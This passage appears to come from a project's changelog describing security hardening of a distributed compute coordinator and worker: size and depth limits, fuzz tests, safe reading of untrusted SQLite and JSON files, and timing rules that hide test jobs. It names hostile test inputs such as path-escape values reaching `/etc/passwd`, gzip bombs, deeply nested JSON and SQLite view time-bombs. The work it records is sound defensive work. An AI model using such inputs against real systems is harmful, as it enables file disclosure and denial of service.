- **No body size limit.** Anyone, no login needed, could send a 1 GB body and the coordinator read all of it into memory before the field checks refused it. Now `MAX_BODY_BYTES` (default 262144 = 256 KiB, allowed 16 KiB to 4 MiB) is enforced before reading: a `Content-Length` over the limit gets `413` without reading a byte; a body sent without a length (chunked) is cut off with `413` as soon as it passes the limit; a broken `Content-Length` gets `400`. The largest honest request (a hidden test with every field at its maximum, every character an escaped emoji) is about 150 KB, so it fits.
- **Deeply nested JSON crashed the request.** A few thousand `[` made Python's JSON reader run out of recursion: a `500` and a stack trace in the log, on any route. Bodies nested deeper than 32 levels now get `400` before parsing (no coordinator request nests deeper than 2; brackets inside strings don't count).
- **A refused body was echoed back.** FastAPI's `422` repeats each wrong value (`"input": ...`): a secret typed into the wrong field, or a 4 MB string. And a number like `1e999` (infinity) in that echo couldn't be written as JSON, so the `422` itself crashed into a `500`. Errors now carry only `type`, `loc` and `msg`.
- **Numbers too big for SQLite.** `GET /v1/rewards/report?until=2^70` crashed (`OverflowError`). `since`/`until` are now `0` to `2^53`, a `422` otherwise.
- **Negative worker timestamps were accepted.** `started_at = -2^70` passed the "completed after started" check. `started_at`/`completed_at` are now `0` to `2^53`.
- **Plain names only.** Worker names (registration and `target_worker`) must be 3-80 of `A-Z a-z 0-9 . _ : -`, so a name can't carry a newline, a NUL, a right-to-left override or HTML into logs, reports or pages. Capability lists: at most 16 lowercase names of up to 64 characters. Already-registered workers aren't touched; the rule applies to new registrations.
- **Order:** the limit runs inside the request logger and rate limiter, so refused requests are still logged (path and status, never the body) and still count toward `RATE_LIMIT_PER_MINUTE`.
- **The fuzz** (`tests/test_input_limits.py`): every API route, with valid operator, submitter and worker credentials, gets odd path segments, odd query values, 11 broken bodies and 19 hostile values in each field of a valid example (about 1,000 requests). A request may be refused, never crash (`5xx`) or show a stack trace. A new route or request type without an example makes the test fail, so it stays complete.
- 38 new tests (1,063 in total). Each fix was switched off once on purpose (13 changes); all were caught, two only after a sharper test was added (see BUILD-LOG 0.5.52).

**Limits:** this checks crashes and resource use from single requests, not slow-sending or slow-reading clients (since 0.5.265 and 0.5.266 `python -m app.serve` cuts those off, see `slow-client-v1` and `slow-reader-v1`) and not a flood from many addresses (threat model #17). A fuzz finds what it tries; it is not a full audit.

## Implemented: worker-side guards against a hostile coordinator (0.5.53, `worker-input-v1`)

Tested in software only. Second pass of the "code audit" item, the other side of the wire: the worker runs on a volunteer's own machine, so a fake coordinator, a mistyped URL or someone in the middle of the connection must not be able to crash it, fill its memory, write on the owner's terminal or steal its key. Before this, `demo_worker.py` read every reply whole with no size limit, let httpx unpack compressed replies, crashed with a stack trace on non-JSON, very deep, `NaN` or 5,000-digit replies (or a list where it expected an object), printed the coordinator's error text and a refused job's id raw to the terminal, saved whatever came back as its key, looped as fast as it could when every job was refused, and would send its key over plain `http://` to any address. New `app/worker_guard.py`, used for every request the worker makes:

- **Size:** a reply over `MAX_RESPONSE_BYTES` (8 MiB; the biggest honest reply, a job at the coordinator's highest body setting, is about 4 MiB) is refused before reading if it says its size, otherwise the moment it passes the limit.
- **No compressed replies:** the worker asks for `Accept-Encoding: identity` and refuses any `Content-Encoding`, because 50 KB of gzip can unpack to 50 MB (or 1 MB to 1 GB).
- **Time:** the whole reply must arrive within 60 s. httpx's own timeout is per read, so a server sending one byte every few seconds could otherwise hold the worker for ever. *(Until 0.5.221 this only covered the body: connecting and waiting for the headers had no deadline. Fixed by `reply-deadline-v1`, see the next section.)*
- **JSON:** nesting deeper than 32, `NaN`/`Infinity`, numbers over 4,300 digits, invalid UTF-8 or anything not a JSON object on a `2xx` is a plain refusal. An error reply with a junk body is just an error.
- **Printing:** every piece of text from the coordinator goes through `say()`: control characters (`ESC` starts colour, cursor, screen-clear and window-title codes), invisible and right-to-left marks and line breaks become `?`, cut to 200 characters.
- **Shapes:** the worker key must be exactly `bnhw_` + 32-128 URL-safe characters before it is saved (a bad one: nothing saved); a job id must be 1-80 of `A-Z a-z 0-9 _ -` before it goes into the submit URL, even on a correctly signed job; `expires_at` must be a whole number; `check_manifest` raises `ManifestError`, never a crash, for any malformed job.
- **Plain http:** `https://` anywhere, `http://` only to this machine (`127.x`, `::1`, `localhost`); another address needs `--allow-plain-http` (a test lab you control), because the worker key would travel readable by anyone on the way. URLs with a user name or password, other schemes and bad ports are refused. Redirects are never followed.
- **Back-off:** after a refused job the worker waits 5, 10, 20, 40, then 60 s each time (reset after a job runs), so a broken or hostile coordinator can't make it spin.
- **Tests** (`tests/test_worker_guard.py`, 103): 16 hostile replies (HTML, 200,000 `[`, `NaN`, 6,000 digits, bad bytes, lists, terminal codes in every field, wrong types, 12.5 MB without a size, gzip, `403`/`500`/`422`/`503` with terminal codes) against each worker step (pinning the coordinator key, enrolling, claiming); every field of a signed job replaced with 15 hostile values; must stop cleanly or carry on, never crash, never print a control character, never pin, save or run anything hostile. Also checked against a real hostile HTTP server on a socket: an endless body was cut at 8 MiB, a declared 5 GiB body refused before reading, a gzip bomb refused, a one-byte-every-0.5 s drip given up at the deadline.
- 21 deliberate breakages of the guards; 20 caught. The one that slipped past is printing the submit reply without `say()`: Python already escapes control characters when it prints a whole dict, so it's a second layer there (see BUILD-LOG 0.5.53).

## Implemented: the reply deadline covers connecting and the headers too (0.5.221, `reply-deadline-v1`)

Tested in software only (real sockets on 127.0.0.1). Code audit, hundred-and-twenty-fifth pass: after `fetch-deadline-v1` (site checker, 0.5.218) and `pypi-fetch-v1` (vulnerability check, 0.5.220), every other place that waits for a web reply was checked for the same "timeout is per read, not per reply" mistake. Three had it:

- **The worker** (`worker_guard.request_json`) promised a whole reply within 60 s but only looked at the clock while reading the *body*. Waiting for the *headers* had no deadline. **Shown on 0.5.220:** headers sent one byte every 0.2 s held a request with a 1 s deadline for 8 s, until the test server gave up. With the worker's real settings (10 s per read, 60 s deadline), one header byte every 9 s could hold a worker for about 40 hours (h11 accepts 16 KiB of unfinished headers): no jobs taken, nothing printed. A coordinator, a stalled proxy or anyone in the middle of the connection could do it.
- **The operator tools** (`OperatorClient`: `challenge_pool`, `submit`, `rehearsal`) share that reader, so the same.
- **The model download** (60 s per read, 3600 s deadline) had the header gap too, and only looked at the clock after each whole 1 MiB block, so a body dripping one byte every 59 s also slipped past its deadline.

Now (`app/http_deadline.py`): `guard(client)` wraps httpx's network layer for every transport the client has (its own and any proxy one from the environment), and `within(seconds)` sets the deadline for the requests inside it. Every connect, TLS handshake, read and write then waits at most the time left, and kept-alive (reused) connections are covered too, because the limit sits on the connection itself. Outside `within`, nothing changes.

- Worker: no headers in time is "no reply from the coordinator within 60 s", treated like any unreachable coordinator (it backs off and asks again). A body that is too slow is still "reply too slow (over 60 s)" and stops the worker, as before.
- Operator tools: running out raises httpx's own timeout error, which the tools already treat as lost contact.
- Model download: "download took longer than N seconds; stopped (use --deadline-minutes for a slow connection)", with nothing left behind.
- If a future httpx or httpcore release no longer looks the way the wrapper expects, the worker stops with one line (`Stopped: ... reply-deadline-v1 ...`) rather than run without the deadline.

**Tests:** `tests/test_reply_deadline.py` (26): dripping headers, dripping body, a server that never answers, a connect that never completes (full listen queue), a TLS handshake that never comes, dripping headers over TLS, a reused connection, an honest slow-ish reply, three replies on one connection each getting their own deadline, the operator client, the model download (headers and body over TLS, an honest download, nothing left behind), proxies from the environment, refusing an unexpected httpx layout. **10 fail (or hang) on 0.5.220.** Deliberate breaks of the fix: see BUILD-LOG 0.5.221.

**Limits:** the DNS lookup before connecting follows the system's own limits, as in the site checker. A request body is sent in one write; the worker's are small (a result), so this can't be drip-read for long.

**Limits:** it protects the worker from replies, not from a coordinator that signs bad jobs with the real key (the coordinator is trusted; signature, pin and hash checks are unchanged). A server that dribbles its *headers* slowly is only bounded by httpx's per-read timeout. Plain http to this machine is still allowed, so anything else on that machine can read the key. Only `demo_worker.py` uses these guards; other tools that talk to the coordinator (`rehearsal`, `challenge_pool`) are run by the operator against their own coordinator.

## Implemented: opening someone else's ledger copy safely (0.5.54, `copy-open-v1`)

Tested in software only. Third pass of the "code audit" item. Ledger copies are published for anyone to download and re-check (`rewards verify --db`, `ledger_copy compare`, `publish_report add|check`), so a copy is a file from a stranger, and a SQLite file can carry more than rows. Before this, the tools opened copies like any database. What could go wrong, and what `app/copy_guard.py` now does before any of our code reads a copy:

- **Views (code inside the file).** A table could be replaced by a view, and our checks read the view without noticing. Shown in a test: a copy whose `submissions` view returns the honest points until a date and adds 1,000 after it verified cleanly against the signed report, while the same kind of file with a past date failed. Same bytes, same sha256, different numbers depending on the reader's clock (or SQLite version, or `random()`). A view can also loop for hours. Now views, triggers and virtual tables are refused.
- **Exact schema:** only the tables `ledger_copy export` writes (the ledger's tables, `copy_info`, SQLite's own `sqlite_sequence`), with the same columns and types, and only the ledger's own indexes (same columns, not partial). The reference schema is built by the same `Ledger` code, so it can't drift.
- **Never changes the file:** opened `?mode=ro&immutable=1`, so a `-journal`, `-wal` or `-shm` beside the copy is ignored and no file is created or rewritten. Shown in a test: a crashed writer's hot journal beside a copy; a plain open rolls it back and changes the copy's sha256, the guarded open leaves both files byte for byte. A WAL-format copy run through `rewards verify`, `compare` and `publish_report` leaves no extra files.
- **Hardened connection:** `trusted_schema=OFF`, `cell_size_check=ON`, `mmap_size=0`, `query_only=ON`, no `ATTACH`, values over 1 MiB refused, and on Python 3.12+ defensive mode with views and triggers switched off at the connection; every connection is stopped after 300 s.
- **Intact:** `PRAGMA integrity_check` must say `ok` (catches an index that quietly disagrees with its table, which a table scan never sees), and every row of every table is read once up front.
- **Sizes and shapes:** a regular file, not empty, at most 512 MiB, starting with the SQLite header (anything else is refused before SQLite parses it); exactly one well-typed `copy_info` row (an empty `copy_info` used to crash with `TypeError`).
- **Where it's used:** `copy_info()` (so `publish_report`, `compare`, `rewards verify --db` and `ledger_copy info` all vet first), and `Ledger(path, untrusted=True)` for every read of a copy. `ledger_copy export` vets its own output before saving it, so an honest export can never produce a copy the tools refuse. `UnsafeCopyError` is a `sqlite3.DatabaseError`, so each tool prints one line (`refusing to read ...`, exit 2) instead of a traceback. Live ledgers (the operator's own, possibly mid-write in WAL mode) are still told apart from copies and opened as before.
- **Tests** (`tests/test_copy_guard.py`, 28): honest copies open and verify unchanged; time-bomb and endless views refused by every tool; 13 schema tricks (trigger, extra view or table, missing table, extra column, changed column type, extra, partial or changed index, zero, two or malformed `copy_info` rows); virtual table; flipped page, truncated file, header only, junk; an index that disagrees with its table; 2 MiB value; size cap; hot journal; WAL-format copy; a query that never ends is stopped; no writes or `ATTACH`; export vets its own output. Run on Python 3.13 (SQLite 3.53) and 3.11 (SQLite 3.45, no `setconfig`).
- 19 deliberate breakages of the guard; 12 caught by the first version of the tests, the other 7 only after adding tests (immutable open, integrity check, virtual tables, header check, `copy_info` types, and the hardened open in `rewards verify` and `compare`). The tests also caught a real bug in the guard itself: the size cap was read once at import time.

**Limits:** it makes reading a copy safe, not its numbers true (that's the signed report, `check_consistency` and `compare`). It can't protect against a bug inside SQLite itself beyond the hardening above, so keep Python up to date. The operator's own tools (`review`, `vouches`, `incident`) read the live ledger as before.

## Implemented: reading JSON files from strangers safely (0.5.55, `json-file-v1`)

Tested in software only. Fourth pass of the "code audit" item. Three tools read JSON someone else wrote: `rewards verify` (a signed report downloaded from /reports/ or anywhere else), `release verify` (a release's manifest, signature file and signer list) and `publish_report check` (the `reports/index.json` the website shows, re-checked by CI on every pull request). What was wrong and what changed:

- **A borrowed fingerprint passed.** The signature block in a report has a `fingerprint` field that is only a label: it isn't signed. `rewards verify --no-db` (without `--public-key`) printed that label as "signed by ...", and tells you to compare it with the coordinator's. Shown in a test: a report with changed points, signed by an attacker's own key, with the real coordinator's fingerprint pasted into the label, printed the real fingerprint and `OK`. Now the label must match the key that signed (else `MISMATCH`), and the tool prints the fingerprint it computes from the key. With `--public-key` (what the /reports/ page tells people to use) it was always refused.
- **The page's numbers were never checked.** `/reports/` shows each period's rigs, results, simulated points, scoring version, fingerprints, file sizes and "history unchanged" from `index.json`. `publish_report check` compared file hashes only, so an edited point total in a pull request passed CI. Now every shown value must equal what the signed report and copy say; the `coordinator` line must be the key that signed the newest period; each fingerprint must belong to its key; entries may hold only the fields `add` writes; `rule`, `notice` and `site` can't be changed.
- **Paths.** An index entry could name any path (`../../x`, `/etc/passwd`) and `check` would hash and open it. Now each period may only point at `<period>/report.json` and `<period>/ledger-copy.sqlite3`, and symlinked files or folders are refused.
- **New `app/json_file.py`**, used by all three tools: a regular file only (a named pipe used to hang the tool; `/dev/zero` filled memory), at most 4 MiB (reports 64 MiB, about 250,000 results), checked before reading and again while reading; strict UTF-8 with no byte-order mark; nested at most 32 deep (100,000 brackets used to crash with a `RecursionError`); no `NaN`/`Infinity`; no key written twice in one object (`"payable_points": 1, "payable_points": 9999` was quietly read as the second, and other programs may read the first). Errors are one line, with file names made safe to print.
- **No more tracebacks:** a top-level list, `null`, a list where `scoring` should be, a huge `period`, or entries that aren't objects used to crash `rewards verify`; now `MISMATCH` (exit 1) or `refusing to read it` (exit 2). `publish_report add` refuses to build on a damaged index instead of crashing.
- **Trailing newlines.** In Python `^abc$` also matches `"abc\n"`. Every hand-written `^...$` pattern in `app/` now ends in `\Z`; that closes a release signer name, commit hash or file hash with a hidden line break, and a log value with a line break being written raw into the log. A test fails if a new `$` pattern appears.
- **Tests** (`tests/test_json_file.py`, 59): 11 kinds of hostile file against the loader, `rewards verify` (with and without `--db`) and the release tools; pipes, devices, folders, a sparse 5 GB file (refused without reading a byte) and a file that grows while it is read; the borrowed-fingerprint report; control codes in labels, file names and keys; 7 wrong shapes inside a report; every shown index value edited one at a time; 3 fingerprint edits; 4 path escapes; 17 malformed index entries; a duplicated key in a published report even with all hashes updated to match. Run on Python 3.13 and 3.11.
- 31 deliberate breakages: 30 caught (5 only after adding tests: size checked before reading, growing file, byte-order-mark message, an older period's fingerprint, an entry listed twice). The one miss: printing the label instead of the computed fingerprint, which can't show anything different while the label check holds (a second layer).

**Limits:** it makes reading these files safe and the page's numbers match the signed files. It doesn't make a report true (the signature, consistency checks and `compare` do that), and a person still has to get the coordinator's key from somewhere they trust.

## Implemented: a hidden test's answer belongs to one model file (0.5.96, `answer-model-v1`)

Tested in software, through the real app. Forty-second pass of the "code audit" item; threat model #1, #8 and #11 (a test that fails honest rigs is worse than no test).

- **Found (old tree, in-process, real pool tool and coordinator):** a pool test's known answer is made by running the model file pinned at the time. After `python -m app.model_registry pin <id> <file> --replace` (same model id, another file: a fresh download, another quantization), `challenge_pool issue` still sent those answers. The coordinator signed each test with the *new* file's hash, the honest rig ran the new file, its answer differed, and both tests failed: the rig got a strike, dropped to tier `suspect` (every result re-checked) and operator health said "decide whether to revoke". Under `sim-points-v2-forfeit` it would also lose that period's unchecked points. Nothing warned anyone.
- **The pool records the file.** `challenge_pool add` stores `answer_model_sha256` with every model test: the file pinned in this machine's registry, or the hash a JSON line gives (it must be that pinned file; anything else is skipped with a reason, never the input). Tests that run no model (`demo:sha256`) record nothing.
- **`issue` keeps old answers back.** A test answered with another file than the one pinned now (or a model no longer pinned) stays in the pool and is never sent; the run says how many, and if nothing usable is left it refuses with the counts. Pin the old file back and they're usable again. `status` counts `matches_pin`, `other_model` and `no_record`. `issue-leads` only counts usable tests.
- **The coordinator checks too.** `POST /v1/challenges` takes `answer_model_sha256`: not the file pinned there, `409` (nothing queued, text "its answer was made with another model file"); for a task that runs no model, `422`; the reply says `answer_model: {checked}`. Optional, so older scripts still work. The pool tool always sends it for model tests; on that `409` (the coordinator's registry pins another file than this machine's) the test goes back and the run stops; a coordinator from before 0.5.96 that ignores it is counted (`model_not_confirmed`) and named in the output.
- **Operator health** counts open jobs (queued, leased or held) whose signed model hash isn't the file pinned now, by kind (`open_jobs_other_model`: normal work, re-checks, hidden tests) and warns: rigs that moved to the new file refuse them, a re-check that expires leaves its original unchecked.
- **Pool files from before 0.5.96** have no record for their model tests, so `issue` keeps those back too. If you made those answers with the file pinned now, `python -m app.challenge_pool stamp-model --pool ...` records it. (No real AI tests exist yet: the pool needs answers from the rig.)
- **Proof:** `tests/test_answer_model.py` (25 tests), **all 25 fail on the old code** (a few only because the new fields are missing; the repro, the coordinator refusal, the health counts and the pool's hold-back fail on behaviour). One older test changed on purpose: it switched the registry under both the pool tool and the coordinator, and the pool tool now stops first (the coordinator's own `422` is still checked there). I broke the new code 14 ways on purpose; 14 caught.
- **Limits:** the record says which file the *operator says* made the answer; the tool can't see how an answer was produced. It doesn't make re-checks of work done on the old file runnable after a re-pin (they still expire; now health says so). The tolerance rule is still a guess until two RX 470s produce real output. Software only; nothing ran on a GPU.

## Implemented: a submitter tool that queues normal work at random moments (0.5.108, `submit-pace-v1`)

Tested in software, through the real app. Fifty-fourth pass of the "code audit" item; threat model #5 (spotting a re-check) and #11 (spotting a hidden test). Closes, on the sending side, the two limits 0.5.106 and 0.5.107 wrote down and the coordinator can't fix alone: a held job sharing a scheduled job's second makes a two-job second ("one of these two was held"), and a batch one bigger than the usual fixed size carried a held job. Both said "have the program that queues work send it at random moments or in batches"; there was no project tool for that side until now.

```bash
python -m app.submit send --file jobs.jsonl --mean-gap 120 --dry-run       # check + plan only
SUBMITTER_TOKEN=... python -m app.submit send --file jobs.jsonl \
    --url http://127.0.0.1:8000 --mean-gap 120                              # one at a time
SUBMITTER_TOKEN=... python -m app.submit send --file jobs.jsonl \
    --url http://127.0.0.1:8000 --mean-gap 600 --pace batches --batch-mean 6
```

- **Shown before (same replay harness, in-process coordinator, two rigs taking everything):** a cron-style script (one job every 120 s, 200 jobs, 20 hidden tests at random moments): every test came out in a second with exactly two jobs, and every two-job second held a test. A script sending 6 jobs every 12 minutes (360 jobs): every batch with a test had 7 or more jobs, and no batch without one did.
- **`--pace random` (default):** one job at a time, the gap before each drawn from an exponential distribution (mean `--mean-gap`), so arrivals form a Poisson process. There is no beat, the coordinator sees neither batches nor a schedule, and its timer releases held jobs at their own random second, which looks like any other arrival. Replay (200 jobs, 20 tests): no test was put in a normal job's second, "no other job within 2 s" flags more than 90% of normal work too, and "how far is this job from its neighbours" separates tests from normal work no better than a coin toss (0.47; 0.39-0.62 over four more seeds).
- **`--pace batches`:** groups queued in the same second, exponential gaps between them, each group's size drawn from a geometric distribution (mean `--batch-mean`, default 6). Geometric sizes are "memoryless": a batch of s+1 is as common relative to s for every s, so a batch with one held job added looks like any batch of that size. Replay (360 jobs, 20 tests): the coordinator sees batches, every test came out inside a batch, and at most one test (by chance) sat in a batch bigger than every batch without one.
- **Checked before anything is sent:** every line is a JSON object with only `POST /v1/jobs` fields (`task_type`, `payload`, `reward_points`, `ttl_seconds`; a hidden-test field like `expected_result` is refused so a test can't go out as normal work), right types (`true` isn't a number), sizes and ranges; `llm:generate` payloads are a JSON object with `model_id` and `prompt` and only the keys the task knows (the coordinator still checks the model pin); the file through `json_file` (regular file, 64 MiB, UTF-8, no `NaN`, no repeated keys, depth 32). Up to 10 bad lines are named; nothing is sent.
- **Safe to point at a coordinator:** the token comes from the environment only (`SUBMITTER_TOKEN`, preferred because it can only queue jobs, else `OPERATOR_TOKEN`); the URL and reply limits are the operator tools' (`operator-client-v1`: https or this machine, no redirects, size and time limits); coordinator text is printed through `screen.say`.
- **While sending:** `429` and `503` wait the `Retry-After` (at most 300 s) and retry the same line up to 5 times. Any other refusal stops the run and says "Resume with --start-at N"; after lost contact or a reply with no job id it says that line may or may not have been queued. Randomness comes from `secrets.SystemRandom`, so nobody can replay the plan from a seed.
- **Operator health:** the "came out alone" and "came out on the beat" warnings now name `python -m app.submit`.
- **Proof:** `tests/test_submit_pace.py` (46 tests): the plan's statistics (mean, spread, the coordinator's own schedule and batch tests on the gaps, the geometric size ratio), bad options, the job file (17 kinds of bad line, missing/folder/empty/non-UTF-8 files), sending (waits, retries and their cap, refusals, lost contact, no job id, resuming, terminal-safe reasons), the command line (dry run, token only from the environment, plain http to another machine refused), the two "without it" replays, the two "with it" replays, and the health warnings. I broke the new code 17 ways on purpose; **17 of 17 caught**.
- **Limits:** this only helps if the program that queues normal work uses it (or does the same thing itself); the coordinator can't make a submitter's rhythm random. A random pace spreads work out, so results come back at random times too. It doesn't choose what to send and never sends hidden tests. Software only, nothing ran on a GPU.

## Implemented: held re-checks and hidden tests come out on the beat of scheduled normal work (0.5.107, `steady-work-v1`)

Tested in software, through the real app. Fifty-third pass of the "code audit" item; threat model #5 (spotting a re-check) and #11 (spotting a hidden test). Closes the limit 0.5.106 wrote down: "if normal work comes as *single* jobs at fixed times, a job in between is still a hint".

- **Shown before the fix** (in-process coordinator, two rigs taking every job as it comes out): a script queues one normal job every 120 s, 120 times. Ten hidden tests sent at random moments from the 25th tick on: the rule "learn the beat (the most common second modulo 120), then call any job more than 2 s off it a test or a re-check" picked out **10 of 10 tests and no normal job**. With AI work and every result re-checked: **90 of 94 re-checks** (the other 4 happened to land on the beat), no normal job.
- **The rule** (`Ledger._rhythm`, which replaces `_bursty`): when normal work of a task type isn't in batches, it "comes on a schedule" when at least 20 of its newest 200 normal jobs exist, the middle gap between them is at least 10 s, and at least 80% of the gaps are within max(2 s, 10% of the middle gap) of it. Then a held job of that type whose wait is over waits for the next normal job of its type and comes out in that same second, one per normal job, exactly as for batches, with the same longest wait (`RELEASE_WITH_WORK_MAX_SECONDS`) and the same "came out alone" warning. A private `held_released_on_beat` event (no job id) is written for each.
- **Left alone:** work at random moments (including gaps drawn like independent arrivals around a 2-minute average) and a beat faster than 10 s (a normal job is already near any second), and batches stay batches.
- **Operator health:** `held_release` gains `schedule_rule`, `scheduled_task_types` (type -> middle gap in seconds) and `released_on_beat_recently`, and a warning while any came out that way in the last hour.
- **After:** the same replays: **0 of 10 tests and 0 of 95 re-checks** off the beat (95 came out in the window this time); normal work unchanged.
- **The honest limit (the warning says it):** a scheduled second that carried a held job has two jobs where normal ones have one, so a rig can tell *one of the two* was held, though not which. In the replay every test shared its second with exactly one normal job. That is still better than before (a rig had to do 1 job honestly, now it has to do 2), but it isn't hidden. To hide tests fully, queue normal work at random moments or in batches.
- **Proof:** `tests/test_steady_work.py` (21 tests): the two "without" replays (must keep leaking with the setting at 0), the two "with" replays, the wait for the next tick, one per tick, a cron job that wobbles by a second, a fast one (every 12 s, give or take 2, where the 2 s floor decides), the 80% line (70% of gaps on the beat isn't a schedule, 80% is), a slow schedule (every 15 minutes, give or take 40 s), random and exponential arrivals not counted, a 5-second beat left alone, fewer than 20 normal jobs, batches stay batches, `0` = off, the longest wait, the health numbers, warning and one-hour window, batches never counted as "on the beat", and the public page. One older health test in `tests/test_release_with_work.py` now expects the three new fields. I broke the new code 16 ways on purpose (share, margins, minimum gap, schedule answer dropped or turned into batches, event dropped or written for batches too, the wait or the carry limited to batches, wrong middle gap, `<` for `<=`, batches no longer first, wrong event counted, warning dropped); the first round caught 13, the three misses (the 80% line, the 2 s floor, the boundary) now have their own tests, and **16 of 16 are caught**.
- **Nothing else changed:** the ledger layout, points, the signed job format, anything a rig sends. Software only, nothing ran on a GPU.

## Implemented: held re-checks and hidden tests come out with batched normal work (0.5.106, `release-with-work-v1`)

Tested in software, through the real app and the real `challenge_pool` code. Fifty-second pass of the "code audit" item; threat model #5 (spotting a re-check) and #11 (spotting a hidden test). Closes the timing gap `test-spread-v1` (0.5.88) wrote down: "they come out at random times rather than when normal work does, so if normal work only ever arrives in big bursts, a lone job between bursts is a hint".

- **Shown before the fix** (in-process coordinator, two rigs taking every job as it comes out): a script queues 8 normal jobs in one second every 15-30 minutes, 12 times. Ten hidden tests sent one at a time between the 3rd and last batch: the rule "a job made with no other job within 2 s is a test or a re-check" picked out **10 of 10 tests and no normal job**. With AI batches and every result re-checked: **64 of 72 re-checks** (the other 8 happened to come out within 2 s of each other), no normal job.
- **The rule** (`Ledger._bursty`): normal work of a task type "comes in batches" when at least 80% of its newest 200 normal jobs (and at least 20 of them) had another normal job of that type within 2 s. Then a held re-check or hidden test of that type whose random wait is over stays held, and the next `POST /v1/jobs` of that type brings it out in the same transaction and second: life starts then, deadline counted and signed from then, public `job_created` in that second. **One per normal job**, oldest first, so a batch of 8 carries at most 8. Work that arrives one job at a time is left to the timer, where a random second already blends in.
- **The longest wait:** `RELEASE_WITH_WORK_MAX_SECONDS` (default 3600 when the coordinator starts normally; `0` = the timer alone, the old behaviour; 0-86400). A held job still waiting that long past its release time comes out alone through the timer, and a private `held_released_alone` event is written (no job id, so nothing reaches a public job page).
- **Operator health:** `held_release` (`rule`, `max_wait_seconds`, `bursty_task_types`, `waiting_for_work`, `released_alone_recently`), a warning when one came out alone in the last hour, and `waiting_for_work` in the `audits` and `hidden_tests` sections. Jobs waiting on purpose no longer count as "past their release time" (that warning still means the release timer isn't running).
- **After:** the same replays: **0 of 10 tests and 0 of 72 re-checks** came out alone; normal work unchanged.
- **Proof:** `tests/test_release_with_work.py` (18 tests). Also covers: the wait, then the next normal job's second; one held job per normal job; work of another task type doesn't release it; the longest wait and its warning; work arriving one at a time and fewer than 20 normal jobs leave the timer alone; `0` turns it off; health numbers; the public page shows only `job_created`; the setting name is known to the `.env` check; the pool tool still issues.
- **Limits:** the first 20 normal jobs of a type, and the time after the last batch, still fall back to the timer (a test sent then can stand out; health says when one comes out alone). If normal work comes as *single* jobs at fixed times (one on the minute), a job in between was still a hint (since 0.5.107, `steady-work-v1` above, it comes out on the beat instead, sharing a scheduled job's second). A batch that's always the same size and comes out one bigger says one of its jobs was held, not which. Nothing in the ledger layout changed. Software only, nothing ran on a GPU.

## Implemented: a warning when a hidden test's question isn't worded like normal work's (0.5.105, `test-frame-v1`)

Tested in software, through the real app and the real `challenge_pool` code. Fifty-first pass of the "code audit" item; threat model #11 (a rig that recognises a hidden test answers it honestly and cheats elsewhere). Follows the limit `test-grid-v1` (0.5.104) and `test-length-v1` (0.5.90) wrote down: "the prompt's wording, language and topic aren't checked".

- **Shown before the fix** (in-process coordinator, one rig taking every job): 30 normal `llm:generate` questions from a script that wraps every question the same way (`Answer in one short line: ...?`), and 10 hidden tests written by hand without that opening, as long as normal questions, with seeds from the same range. The rule "no opening = test" picked out **10 of 10 tests, with no normal job flagged**, before running any. Operator health said nothing: settings, number ranges, steps and lengths all fit.
- **The rule** (`tasks.work_frame`, `tasks.unlike_work_frame`): from the newest 200 normal questions of the same type (at least 20), the longest opening they all share, the longest ending they all share, and three yes/no traits they may all agree on: letters or signs outside plain ASCII (`text_non_ascii`: accents, other alphabets, emoji, curly quotes), digits (`text_digits`), a space or line break at either end (`text_outer_space`). A test that lacks the shared opening (`text_start`) or ending (`text_end`), or differs on a trait every normal question agrees on, stands out. Normal questions that vary (typed by hand, different openings and endings, some with digits) share nothing, so nothing is compared. For `demo:sha256` the whole payload is the question.
- **Where it applies:** operator health (`hidden_test_frames`: `open`, `unlike_work`, the trait names, and a warning naming them) and the blend check (`blend-check-v1`): `POST /v1/challenges` with `blend_check: true`, which `challenge_pool issue` and `issue-leads` send by default, refuses such a test (`409`, nothing queued) and the pool keeps it. Neither shows the opening, the question or which test.
- **How often it's wrong:** an opening or ending shared by chance practically never happens. A trait only some normal questions have (a digit in 1 of 10) can be missing from all of the newest ones by chance; a test that has it is then really the odd one out, a weak tell. The worst case for one trait is about 1 test in 57 with only 20 normal questions to compare and 1 in 550 with the 200 the coordinator uses once it has them. In a simulation with natural questions (10% with a digit, 3% with an accent), 20 normal questions flagged under 4% of tests drawn the same way and 200 under 0.4%; every test without a shared opening was caught. A flagged test isn't lost: it stays in the pool for later.
- **Proof:** `tests/test_test_frame.py` (20 tests), **19 fail on the old code** (the 20th checks that varied normal work gives no frame, so it passes on both on purpose). The leak replay also run on the old code with only the new warning check removed: 10 of 10 spotted, no older warning. Also: a missing ending, each trait both ways (an accent among plain ASCII, plain English among Russian, a digit, a stray line break), 19 normal questions too few and 20 enough, only open tests and only the newest normal work counting, `demo:sha256` inputs, the blend check refusing and accepting, `challenge_pool issue` keeping unwrapped tests, the check and the warning always agreeing, and no text in the warning. 13 deliberate breaks of the new code, all caught. Four older test files changed on purpose: their hidden tests were worded unlike their own normal work (normal `normal job 3`, test `hidden job 1`; normal `work 3`, test random hex), which is exactly the tell this rule catches, so their tests are now worded like their normal work; what each of them checks is unchanged.
- **Limits:** a warning and a pre-send check, not a fix: the coordinator can't reword a test without changing its right answer, so you write tests the way normal work is written. A test that keeps the template but differs in the middle (another topic, another style, other words) isn't caught, nor is a language change inside one alphabet (French among English). Nothing in the ledger layout changed. Software only, nothing ran on a GPU.

## Implemented: a warning when a hidden test's number is off normal work's step (0.5.104, `test-grid-v1`)

Tested in software, through the real app. Fiftieth pass of the "code audit" item; threat model #11 (a rig that recognises a hidden test answers it honestly and cheats elsewhere). Follows the limit `test-range-v1` (0.5.89) wrote down: "a test value inside normal work's range but in a spot normal work never uses (normal seeds all even, test seed odd) isn't caught".

- **Shown before the fix** (in-process coordinator, one rig taking every job): 30 normal `llm:generate` jobs from a script that only draws even seeds (2-2000), 10 hidden tests with odd seeds inside that range. The rule "odd seed = test" picked out **10 of 10 tests, with no normal job flagged**, before running any of them. Operator health said nothing: every seed was different (so `test-settings-v1` stayed quiet) and inside the range (so `test-range-v1` did too).
- **The rule** (`tasks.work_step`, `tasks.off_work_grid`): the *step* of normal work's values is the largest whole number that divides the distance between every pair of them (even seeds: 2; odd seeds only: also 2, since the distances are even; `max_tokens` rounded to 8: 8; seeds 7, 1007, 2007...: 1000). When that step is 2 or more, a test value that isn't a whole number of steps from normal work's values is off the grid. Same conditions as `test-range-v1`: at least 20 of the newest 200 normal jobs of the same type, and only for settings normal work spreads out (settings it keeps to a few values are `test-settings-v1`'s).
